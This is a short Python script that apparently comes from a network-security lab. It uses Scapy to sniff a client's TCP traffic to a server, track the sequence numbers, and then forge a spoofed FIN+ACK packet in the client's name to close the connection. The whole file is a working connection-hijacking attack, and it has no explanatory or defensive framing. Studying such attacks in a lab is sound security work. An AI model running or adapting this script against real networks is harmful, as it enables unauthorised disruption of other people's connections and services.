#!/usr/bin/env python3

from scapy.all import sniff, send, IP, TCP
import sys

IFACE = "enp0s3"
SERVER_IP = "192.168.56.101"
SERVER_PORT = 5020

state = {
    "client_ip": None,
    "client_port": None,
    "last_seq": None,
    "last_ack": None,
    "last_payload_len": 0,
    "packets_seen": 0,
}

PACKETS_TO_OBSERVE = 6 


def handle_packet(packet):
    if not (packet.haslayer(IP) and packet.haslayer(TCP)):
        return

    ip_layer = packet[IP]
    tcp_layer = packet[TCP]

    if ip_layer.dst != SERVER_IP and ip_layer.src != SERVER_IP:
        return

    if ip_layer.src == SERVER_IP:
        return  

    # This packet is client -> server
    state["client_ip"] = ip_layer.src
    state["client_port"] = tcp_layer.sport
    state["last_seq"] = tcp_layer.seq
    state["last_ack"] = tcp_layer.ack
    state["last_payload_len"] = len(bytes(tcp_layer.payload))
    state["packets_seen"] += 1

    print(f"  Observed packet #{state['packets_seen']} from "
          f"{state['client_ip']}:{state['client_port']} "
          f"seq={tcp_layer.seq} ack={tcp_layer.ack} "
          f"payload_len={state['last_payload_len']}")


def craft_and_send_fin():
    if state["client_ip"] is None:
        print("Never observed any client traffic, nothing to spoof.")
        sys.exit(1)

    next_seq = state["last_seq"] + state["last_payload_len"]

    spoofed_packet = (
        IP(src=state["client_ip"], dst=SERVER_IP) /
        TCP(
            sport=state["client_port"],
            dport=SERVER_PORT,
            flags="FA",  # FIN + ACK
            seq=next_seq,
            ack=state["last_ack"],
        )
    )

    print(f"\nForging FIN+ACK packet:")
    print(f"  Spoofed source: {state['client_ip']}:{state['client_port']}")
    print(f"  Destination:    {SERVER_IP}:{SERVER_PORT}")
    print(f"  seq={next_seq} ack={state['last_ack']}")
    print("\nSending...")

    send(spoofed_packet, iface=IFACE, verbose=False)
    print("Sent.")


def main():
    print(f"Sniffing on {IFACE} for traffic to {SERVER_IP}:{SERVER_PORT}...")
    print(f"Waiting to observe {PACKETS_TO_OBSERVE} packets from the client side.")
    print("Type in data\n")

    sniff(
        iface=IFACE,
        filter=f"tcp and host {SERVER_IP}",
        prn=handle_packet,
        stop_filter=lambda pkt: state["packets_seen"] >= PACKETS_TO_OBSERVE,
        timeout=60,
    )

    craft_and_send_fin()


if __name__ == "__main__":
    main()
